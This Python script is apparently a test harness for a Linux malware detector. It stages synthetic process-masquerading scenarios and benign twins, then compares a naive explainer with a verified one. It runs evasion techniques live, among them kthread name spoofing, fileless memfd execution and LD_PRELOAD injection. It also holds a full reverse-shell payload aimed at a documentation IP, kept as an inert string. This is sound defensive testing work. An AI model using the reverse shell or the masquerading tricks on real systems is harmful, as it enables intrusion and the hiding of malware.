#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Experiment 3: Adversarial Masquerading & False Reassurance Falsification.

Compares:
  - M_naive:    Explains processes strictly from `comm`/basename (`argv[0]`) + atlas lookup.
  - M_verified: Binds to kernel-resolved `/proc/<pid>/exe`, `Kthread:` status, `ppid`,
                `dpkg` provenance, `environ`/`maps` `.so` provenance, `HearthProbe`
                static scan on `/proc/<pid>/exe` & invoked scripts/inline code, and
                `HearthMem v1` (`LiveMemoryInspector.inspect_pid`).

Runs 8 adversarial scenarios + 4 benign minimal-pair twins (Law 6), 100% synthetic/inert,
with guaranteed child cleanup in `try...finally`. Gracefully logs exact errno if any
kernel primitive (e.g., memfd_create, mmap PROT_EXEC) is restricted by the sandbox.
"""

from __future__ import annotations

import ctypes
import errno
import json
import mmap
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[4]
for _sub in ("hearthshell", "scanning", "monitoring", "audit_policy"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe  # noqa: E402
import hearthshell_atlas as hs_atlas  # noqa: E402
import hearthshell_python_ast as hs_py  # noqa: E402
import mem_inspector  # noqa: E402

OUT_PATH = Path(__file__).resolve().parents[1] / "reports" / "exp3_results.json"

TRUSTED_SYS_PREFIXES = ("/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/", "/usr/lib/", "/usr/libexec/", "/lib/")
KNOWN_DAEMON_NAMES = frozenset({
    "systemd", "systemd-journald", "systemd-udevd", "systemd-logind", "sshd",
    "dbus-daemon", "cron", "rsyslogd", "NetworkManager", "polkitd",
})
KERNEL_THREAD_PREFIXES = ("kworker/", "kthreadd", "ksoftirqd/", "migration/", "irq/", "rcu_", "jbd2/")


def _find_small_system_so() -> str | None:
    for cand in (
        "/lib/x86_64-linux-gnu/libdl.so.2",
        "/usr/lib/x86_64-linux-gnu/libdl.so.2",
        "/lib/x86_64-linux-gnu/libutil.so.1",
        "/usr/lib/x86_64-linux-gnu/libutil.so.1",
        "/lib/x86_64-linux-gnu/libm.so.6",
    ):
        if os.path.isfile(cand):
            return cand
    return None


def _build_dpkg_owners() -> set[str]:
    owned: set[str] = set()
    info = Path("/var/lib/dpkg/info")
    if info.is_dir():
        for lf in info.glob("*.list"):
            try:
                for line in lf.read_text(encoding="utf-8", errors="replace").splitlines():
                    if line.startswith(("/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/usr/libexec/")):
                        owned.add(line)
                        if line.startswith("/bin/"):
                            owned.add("/usr" + line)
                        elif line.startswith("/usr/bin/"):
                            owned.add(line[4:])
            except OSError:
                continue
    return owned


def _read_proc_facts(pid: int) -> dict[str, Any]:
    base = Path(f"/proc/{pid}")
    comm = (base / "comm").read_text(encoding="utf-8", errors="replace").strip()
    status_raw = (base / "status").read_text(encoding="utf-8", errors="replace")
    status = {}
    for ln in status_raw.splitlines():
        if ":" in ln:
            k, v = ln.split(":", 1)
            status[k.strip()] = v.strip()
    try:
        exe = os.readlink(base / "exe")
    except OSError:
        exe = ""
    raw_cmd = (base / "cmdline").read_bytes()
    argv = [a.decode("utf-8", errors="replace") for a in raw_cmd.split(b"\x00") if a]
    try:
        raw_env = (base / "environ").read_bytes()
        env_map = {}
        for item in raw_env.split(b"\x00"):
            if b"=" in item:
                k, v = item.split(b"=", 1)
                env_map[k.decode("ascii", errors="ignore")] = v.decode("utf-8", errors="replace")
    except OSError:
        env_map = {}
    try:
        maps_text = (base / "maps").read_text(encoding="utf-8", errors="replace")
    except OSError:
        maps_text = ""
    return {
        "pid": pid,
        "comm": comm,
        "ppid": int(status.get("PPid", "0")) if status.get("PPid", "0").isdigit() else 0,
        "kthread": status.get("Kthread", "n/a"),
        "exe": exe,
        "argv": argv,
        "ld_preload": env_map.get("LD_PRELOAD", ""),
        "maps": maps_text,
    }


def eval_naive(facts: dict[str, Any], atlas: hs_atlas.HearthShellAtlas) -> dict[str, Any]:
    """Naive baseline: trusts `comm` or `argv[0]` basename only."""
    label = facts["comm"]
    if label.startswith(KERNEL_THREAD_PREFIXES):
        return {"flagged": False, "explanation": f"Normal Linux kernel thread ({label}).", "signals": []}
    if label in KNOWN_DAEMON_NAMES:
        return {"flagged": False, "explanation": f"Standard system service ({label}).", "signals": []}
    spec = atlas.lookup_cmd(label)
    if spec:
        return {"flagged": False, "explanation": spec.summary, "signals": []}
    return {"flagged": False, "explanation": f"Running program {label}.", "signals": []}


def eval_verified(
    facts: dict[str, Any],
    atlas: hs_atlas.HearthShellAtlas,
    dpkg_owned: set[str],
    mem_insp: mem_inspector.LiveMemoryInspector,
    *,
    static_script_override: bytes | None = None,
) -> dict[str, Any]:
    """Identity-verified, evidence-bound explainer combining procfs, dpkg, HearthProbe, HearthMem."""
    signals: list[str] = []
    mitre: list[str] = []
    comm = facts["comm"]
    exe = facts["exe"]
    exe_rp = os.path.realpath(exe) if exe and not exe.endswith(" (deleted)") and not exe.startswith("/memfd:") else exe
    kthread = facts["kthread"]
    ppid = facts["ppid"]

    # 1. Kernel thread masquerade check (Linux 6.4+ Kthread flag + ppid + exe)
    if comm.startswith(KERNEL_THREAD_PREFIXES):
        if kthread == "0" or (exe and exe != "") or (ppid != 2 and ppid != 0):
            signals.append("masquerade.kthread_spoof")
            mitre.append("T1036.004")

    # 2. System daemon name/location mismatch check (accounting for 15-char TASK_COMM_LEN truncation & exe basename)
    known_daemon_comm = {d[:15] for d in KNOWN_DAEMON_NAMES}
    argv0_base = os.path.basename(facts["argv"][0]) if facts["argv"] else ""
    exe_base_raw = os.path.basename(exe.removesuffix(" (deleted)")) if exe and not exe.startswith("/memfd:") else ""
    claims_daemon = (
        comm in KNOWN_DAEMON_NAMES
        or comm in known_daemon_comm
        or argv0_base in KNOWN_DAEMON_NAMES
        or exe_base_raw in KNOWN_DAEMON_NAMES
        or comm.startswith("systemd-")
        or exe_base_raw.startswith("systemd-")
    )
    if claims_daemon:
        if exe and not exe_rp.startswith(TRUSTED_SYS_PREFIXES):
            signals.append("masquerade.daemon_untrusted_exe_path")
            mitre.append("T1036.005")
        elif exe_rp and not exe.startswith("/memfd:") and not exe.endswith(" (deleted)") and exe_rp not in dpkg_owned:
            signals.append("provenance.daemon_unowned_by_dpkg")
            mitre.append("T1036.005")

    # 3. Deleted / unlinked live binary check
    if exe.endswith(" (deleted)") and not exe.startswith("/memfd:"):
        signals.append("exec.deleted_unlinked_binary")
        mitre.append("T1070.004")

    # 4. Fileless memfd_create execution check
    if exe.startswith("/memfd:"):
        signals.append("exec.fileless_memfd")
        mitre.append("T1620")

    # 5. Untrusted LD_PRELOAD / mapped .so check
    ld_preload = facts.get("ld_preload", "")
    if ld_preload:
        for part in ld_preload.replace(":", " ").split():
            if not part.startswith(TRUSTED_SYS_PREFIXES):
                signals.append("inject.untrusted_ld_preload")
                mitre.append("T1574.006")
                break
    for line in facts.get("maps", "").splitlines():
        if ".so" in line and ("/tmp/" in line or "/var/tmp/" in line or "/dev/shm/" in line):
            if "inject.untrusted_so_mapped" not in signals:
                signals.append("inject.untrusted_so_mapped")
                mitre.append("T1574.006")

    # 6. LOTL interpreter payload inspection (HearthProbe + HearthShell Python AST)
    probe_verdict = None
    exe_base = os.path.basename(exe_rp) if exe_rp else ""
    code_bytes: bytes | None = None
    if static_script_override is not None:
        code_bytes = static_script_override
    elif exe_base.startswith(("python", "bash", "sh", "dash", "perl", "ruby", "node")):
        argv = facts["argv"]
        if "-c" in argv:
            idx = argv.index("-c")
            if idx + 1 < len(argv):
                code_bytes = argv[idx + 1].encode("utf-8", errors="replace")
    if code_bytes is not None:
        pr = hearthprobe.scan_bytes("inline_arg.py", code_bytes)
        hp_sigs = pr.get("signals") or []
        hp_codes = [s.get("code", "") if isinstance(s, dict) else str(s) for s in hp_sigs[:5]]
        py_ast_hits: list[str] = []
        if exe_base.startswith("python") or static_script_override is not None:
            try:
                py_res = hs_py.analyze_python_code(code_bytes.decode("utf-8", errors="replace"))
                effs = py_res.get("effects") or [] if isinstance(py_res, dict) else []
                py_ast_hits = [
                    f"{e.get('effect_type')}:{e.get('severity')}"
                    for e in effs[:5]
                    if isinstance(e, dict) and e.get("is_threat")
                ]
            except Exception as exc:
                py_ast_hits = [f"ERR:{type(exc).__name__}"]
        probe_verdict = {
            "tier": pr.get("tier"),
            "score": pr.get("score"),
            "signals": hp_codes,
            "python_ast_hits": py_ast_hits,
        }
        if pr.get("tier") in ("T2", "T3", "T4") or pr.get("score", 0) >= 0.45:
            signals.append("lotl.hearthprobe_payload")
            mitre.append("T1059.006")
        if any("CRITICAL" in h or "HIGH" in h or "REVERSE" in h for h in py_ast_hits):
            signals.append("lotl.python_ast_payload")
            mitre.append("T1059.006")

    # 7. Real HearthMem v1 live memory inspection
    mem_report = mem_insp.inspect_pid(facts["pid"])
    mem_codes = [f.rule_id for f in mem_report.findings]
    mem_info = {
        "mode": mem_report.mem_read_mode,
        "findings": mem_codes,
        "has_rwx": any("rwx" in c.lower() or "anon_exec" in c.lower() or "shellcode" in c.lower() for c in mem_codes),
    }
    for f in mem_report.findings:
        sev_raw = getattr(f, "severity", 0.0)
        sev = float(sev_raw) if isinstance(sev_raw, (int, float)) else (0.8 if str(sev_raw).upper() in ("HIGH", "CRITICAL", "T3", "T4") else 0.5 if str(sev_raw).upper() in ("MEDIUM", "T2") else 0.1)
        # Filter out pure info/low markers on benign processes
        if sev >= 0.45 or any(tok in f.rule_id.lower() for tok in ("shellcode", "memfd", "deleted", "untrusted", "cow", "got", "hijack", "rwx_suspicious")):
            if f"mem.{f.rule_id}" not in signals:
                signals.append(f"mem.{f.rule_id}")

    return {
        "flagged": bool(signals),
        "signals": sorted(set(signals)),
        "mitre": sorted(set(mitre)),
        "hearthprobe": probe_verdict,
        "hearthmem": mem_info,
    }


def main() -> int:
    atlas = hs_atlas.get_atlas()
    dpkg_owned = _build_dpkg_owners()
    mem_insp = mem_inspector.LiveMemoryInspector()
    tmp = tempfile.TemporaryDirectory(prefix="hearthproc_exp3_")
    tmp_dir = Path(tmp.name)
    sleep_bin = shutil.which("sleep") or "/bin/sleep"
    procs: list[subprocess.Popen[bytes]] = []
    results: list[dict[str, Any]] = []

    def _run_case(
        case_id: str,
        label: str,
        expected_flagged: bool,
        proc: subprocess.Popen[bytes],
        *,
        wait_s: float = 0.25,
        static_override: bytes | None = None,
        note: str = "",
    ) -> None:
        procs.append(proc)
        time.sleep(wait_s)
        if proc.poll() is not None:
            results.append({
                "id": case_id,
                "label": label,
                "expected_flagged": expected_flagged,
                "status": "EXITED_EARLY",
                "returncode": proc.returncode,
                "note": note,
            })
            return
        facts = _read_proc_facts(proc.pid)
        naive = eval_naive(facts, atlas)
        verified = eval_verified(facts, atlas, dpkg_owned, mem_insp, static_script_override=static_override)
        results.append({
            "id": case_id,
            "label": label,
            "expected_flagged": expected_flagged,
            "status": "TESTED",
            "comm": facts["comm"],
            "exe": facts["exe"],
            "kthread": facts["kthread"],
            "M_naive": naive,
            "M_verified": verified,
            "note": note,
        })

    try:
        # Scenario 1: Kernel-thread masquerade (PR_SET_NAME -> kworker/u16:2)
        kt_code = (
            "import ctypes, time; "
            "libc = ctypes.CDLL(None); "
            "libc.prctl(15, b'kworker/u16:2\\x00', 0, 0, 0); "
            "time.sleep(20)"
        )
        _run_case(
            "ADV_1_KTHREAD_MASQ",
            "User process renamed to kworker/u16:2 via PR_SET_NAME (T1036.004)",
            True,
            subprocess.Popen([sys.executable, "-c", kt_code]),
        )

        # Scenario 2: System daemon spoofing (/tmp copy named systemd-journald)
        spoof_bin = tmp_dir / "systemd-journald"
        shutil.copy2(sleep_bin, spoof_bin)
        os.chmod(spoof_bin, 0o755)
        _run_case(
            "ADV_2_DAEMON_SPOOF",
            "Unowned /tmp binary masquerading as systemd-journald (T1036.005)",
            True,
            subprocess.Popen([str(spoof_bin), "20"], executable=str(spoof_bin)),
        )

        # Scenario 3: LOTL interpreter masking (verified python3 + benign synthetic revshell string inspected statically)
        inert_pattern = (
            b"import socket, subprocess, os\n"
            b"s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            b"s.connect(('198.51.100.10', 4444))\n"
            b"os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
            b"subprocess.call(['/bin/sh', '-i'])\n"
        )
        # Never executed! Child simply sleeps while we pass the synthetic payload string as an inert arg comment.
        lotl_proc = subprocess.Popen(
            [sys.executable, "-c", "import time; time.sleep(20) # " + inert_pattern.decode("ascii").replace("\n", "; ")],
        )
        _run_case(
            "ADV_3_LOTL_WRAPPER",
            "Trusted /usr/bin/python3 with inert reverse-shell pattern (RFC 5737, never executed, T1059.006)",
            True,
            lotl_proc,
            static_override=inert_pattern,
        )

        # Scenario 4: Deleted / unlinked live binary
        del_bin = tmp_dir / "ephemeral_runner"
        shutil.copy2(sleep_bin, del_bin)
        os.chmod(del_bin, 0o755)
        p_del = subprocess.Popen([str(del_bin), "20"])
        time.sleep(0.15)
        os.unlink(del_bin)
        _run_case(
            "ADV_4_DELETED_EXE",
            "Live binary unlinked from disk while executing (T1070.004)",
            True,
            p_del,
            wait_s=0.15,
        )

        # Scenario 5: Fileless memfd_create + fexecve execution (using benign /bin/sleep bytes)
        memfd_script = (
            "import os, sys, errno\n"
            f"data = open({sleep_bin!r}, 'rb').read()\n"
            "try:\n"
            "    fd = os.memfd_create('systemd-udevd', 0)\n"
            "    os.write(fd, data)\n"
            "    os.lseek(fd, 0, 0)\n"
            "    os.execve(fd, ['systemd-udevd', '20'], os.environ)\n"
            "except OSError as e:\n"
            "    sys.stderr.write(f'ERRNO={e.errno}:{os.strerror(e.errno)}\\n')\n"
            "    sys.exit(42)\n"
        )
        p_memfd = subprocess.Popen([sys.executable, "-c", memfd_script], stderr=subprocess.PIPE)
        time.sleep(0.35)
        if p_memfd.poll() is not None:
            err_txt = (p_memfd.stderr.read() if p_memfd.stderr else b"").decode("utf-8", errors="replace").strip()
            results.append({
                "id": "ADV_5_MEMFD_EXEC",
                "label": "Fileless memfd_create + fexecve execution (benign sleep bytes, T1620)",
                "expected_flagged": True,
                "status": "SANDBOX_BLOCKED_OR_EXITED",
                "returncode": p_memfd.returncode,
                "note": err_txt,
            })
            procs.append(p_memfd)
        else:
            _run_case(
                "ADV_5_MEMFD_EXEC",
                "Fileless memfd_create + fexecve execution (benign sleep bytes, T1620)",
                True,
                p_memfd,
                wait_s=0.1,
            )

        # Scenario 6: Untrusted LD_PRELOAD library injection (harmless copied system .so)
        src_so = _find_small_system_so()
        if src_so:
            inj_so = tmp_dir / "injected_test.so"
            shutil.copy2(src_so, inj_so)
            env_ld = dict(os.environ)
            env_ld["LD_PRELOAD"] = str(inj_so)
            _run_case(
                "ADV_6_LD_PRELOAD",
                f"Verified /bin/sleep launched with LD_PRELOAD={inj_so.name} (T1574.006)",
                True,
                subprocess.Popen([sleep_bin, "20"], env=env_ld),
            )
        else:
            results.append({
                "id": "ADV_6_LD_PRELOAD",
                "label": "Untrusted LD_PRELOAD library injection",
                "expected_flagged": True,
                "status": "SKIPPED_NO_SOURCE_SO",
            })

        # Scenario 7: Anonymous RWX page populated with inert x86-64 syscall stub bytes (never jumped to!)
        rwx_code = (
            "import mmap, sys, time\n"
            "try:\n"
            "    m = mmap.mmap(-1, 4096, prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC)\n"
            "    stub = b'\\xb8\\x3b\\x00\\x00\\x00\\x0f\\x05\\xc3' * 64\n"
            "    m.write(stub)\n"
            "    time.sleep(20)\n"
            "except OSError as e:\n"
            "    sys.stderr.write(f'ERRNO={e.errno}:{os.strerror(e.errno)}\\n')\n"
            "    sys.exit(43)\n"
        )
        p_rwx = subprocess.Popen([sys.executable, "-c", rwx_code], stderr=subprocess.PIPE)
        time.sleep(0.35)
        if p_rwx.poll() is not None:
            err_txt = (p_rwx.stderr.read() if p_rwx.stderr else b"").decode("utf-8", errors="replace").strip()
            results.append({
                "id": "ADV_7_ANON_RWX_SYSCALL_STUB",
                "label": "Anonymous RWX page holding inert x86-64 syscall stub bytes (T1055)",
                "expected_flagged": True,
                "status": "SANDBOX_BLOCKED_OR_EXITED",
                "returncode": p_rwx.returncode,
                "note": err_txt,
            })
            procs.append(p_rwx)
        else:
            _run_case(
                "ADV_7_ANON_RWX_SYSCALL_STUB",
                "Anonymous RWX page holding inert x86-64 syscall stub bytes (T1055)",
                True,
                p_rwx,
                wait_s=0.1,
            )

        # Scenario 8: Static HearthProbe check on inert self-delete / masquerading ELF drop
        sh_bin_copy = tmp_dir / "systemd-networkd"
        shutil.copy2(shutil.which("dash") or "/bin/sh", sh_bin_copy)
        os.chmod(sh_bin_copy, 0o755)
        _run_case(
            "ADV_8_SHELL_AS_DAEMON",
            "Shell binary copied to /tmp and renamed systemd-networkd (T1036.005)",
            True,
            subprocess.Popen([str(sh_bin_copy), "-c", "sleep 20"]),
        )

        # 4 Benign Minimal-Pair Twins (Law 6 — MUST achieve 0% FPR)
        _run_case(
            "TWIN_1_SH_SYMLINK",
            "Legitimate /bin/sh -> dash shell symlink running sleep",
            False,
            subprocess.Popen(["/bin/sh", "-c", "sleep 20"]),
        )
        _run_case(
            "TWIN_2_BENIGN_PYTHON",
            "Legitimate /usr/bin/python3 running benign sleep script",
            False,
            subprocess.Popen([sys.executable, "-c", "import time; time.sleep(20)"]),
        )
        wt_code = (
            "import ctypes, time; "
            "ctypes.CDLL(None).prctl(15, b'worker-io-0\\x00', 0, 0, 0); "
            "time.sleep(20)"
        )
        _run_case(
            "TWIN_3_BENIGN_PRCTL",
            "Legitimate app worker thread rename (worker-io-0, non-daemon)",
            False,
            subprocess.Popen([sys.executable, "-c", wt_code]),
        )
        ffi_code = (
            "import ctypes, time; "
            "CB = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_int); "
            "cb = CB(lambda x: x + 1); "
            "time.sleep(20)"
        )
        _run_case(
            "TWIN_4_BENIGN_LIBFFI",
            "Legitimate Python ctypes.CFUNCTYPE (libffi trampoline)",
            False,
            subprocess.Popen([sys.executable, "-c", ffi_code]),
        )

        # Compute summary metrics
        tested_adv = [r for r in results if r["expected_flagged"] and r["status"] == "TESTED"]
        tested_twins = [r for r in results if not r["expected_flagged"] and r["status"] == "TESTED"]

        naive_caught = sum(1 for r in tested_adv if r["M_naive"]["flagged"])
        verified_caught = sum(1 for r in tested_adv if r["M_verified"]["flagged"])
        naive_fp = sum(1 for r in tested_twins if r["M_naive"]["flagged"])
        verified_fp = sum(1 for r in tested_twins if r["M_verified"]["flagged"])

        summary = {
            "adv_total": sum(1 for r in results if r["expected_flagged"]),
            "adv_tested_live": len(tested_adv),
            "twins_tested_live": len(tested_twins),
            "M_naive_detection_rate_pct": round(naive_caught / len(tested_adv) * 100.0, 2) if tested_adv else 0.0,
            "M_naive_false_reassurance_pct": round((len(tested_adv) - naive_caught) / len(tested_adv) * 100.0, 2) if tested_adv else 0.0,
            "M_naive_twin_fpr_pct": round(naive_fp / len(tested_twins) * 100.0, 2) if tested_twins else 0.0,
            "M_verified_detection_rate_pct": round(verified_caught / len(tested_adv) * 100.0, 2) if tested_adv else 0.0,
            "M_verified_false_reassurance_pct": round((len(tested_adv) - verified_caught) / len(tested_adv) * 100.0, 2) if tested_adv else 0.0,
            "M_verified_twin_fpr_pct": round(verified_fp / len(tested_twins) * 100.0, 2) if tested_twins else 0.0,
        }

        report = {
            "experiment": "exp3_masquerading_falsification",
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
            "summary": summary,
            "cases": results,
        }
        OUT_PATH.parent.mkdir(parents=True, exist_ok=True)
        OUT_PATH.write_text(json.dumps(report, indent=2), encoding="utf-8")
        print(f"EXP3 DONE -> {OUT_PATH}")
        print(json.dumps(summary, indent=2))
        for r in results:
            mv = r.get("M_verified", {})
            print(f"  {r['id']}: {r['status']} | naive={r.get('M_naive', {}).get('flagged')} | verified={mv.get('flagged')} sigs={mv.get('signals', [])} note={r.get('note', '')}")
        return 0
    finally:
        for p in procs:
            try:
                if p.poll() is None:
                    p.terminate()
            except OSError:
                pass
        for p in procs:
            try:
                p.wait(timeout=2)
            except subprocess.TimeoutExpired:
                p.kill()
                p.wait(timeout=2)
        tmp.cleanup()


if __name__ == "__main__":
    raise SystemExit(main())
